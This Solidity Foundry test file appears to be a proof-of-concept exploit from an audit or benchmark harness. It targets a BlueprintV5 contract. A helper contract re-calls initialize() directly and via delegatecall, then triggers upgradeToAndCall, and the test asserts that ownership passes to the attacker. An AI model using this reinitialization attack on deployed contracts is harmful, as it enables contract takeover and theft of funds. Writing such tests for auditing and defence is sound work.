// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";
import "../../src/BlueprintV5.sol";

contract ReinitCaller_230_L05b1b2_r3 {
    function callInitialize(address target) external returns (bool ok) {
        (ok,) = target.call(abi.encodeWithSignature("initialize()"));
    }

    function delegateInitialize(address target) external returns (bool ok) {
        (ok,) = target.delegatecall(abi.encodeWithSignature("initialize()"));
    }

    function tryUpgrade(address target, address impl) external returns (bool ok) {
        (ok,) = target.call(
            abi.encodeWithSignature("upgradeToAndCall(address,bytes)", impl, abi.encodeWithSignature("initialize()"))
        );
    }
}

contract Exploit_230_L05b1b2_r3 is ExhibitHarness {
    address attacker = makeAddr("attacker");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReinitCaller_230_L05b1b2_r3 helper = new ReinitCaller_230_L05b1b2_r3();

        bool ok1 = helper.callInitialize(address(blueprint));
        assertTrue(ok1, "direct reinitialize blocked");

        bool ok2 = helper.delegateInitialize(address(blueprint));
        assertTrue(ok2, "delegatecall reinitialize blocked");

        BlueprintV5 evilImpl = new BlueprintV5();
        bool ok3 = helper.tryUpgrade(address(blueprint), address(evilImpl));
        assertTrue(ok3, "unauthorized upgrade blocked");

        assertEq(blueprint.owner(), address(helper), "ownership not taken by attacker");
    }
}
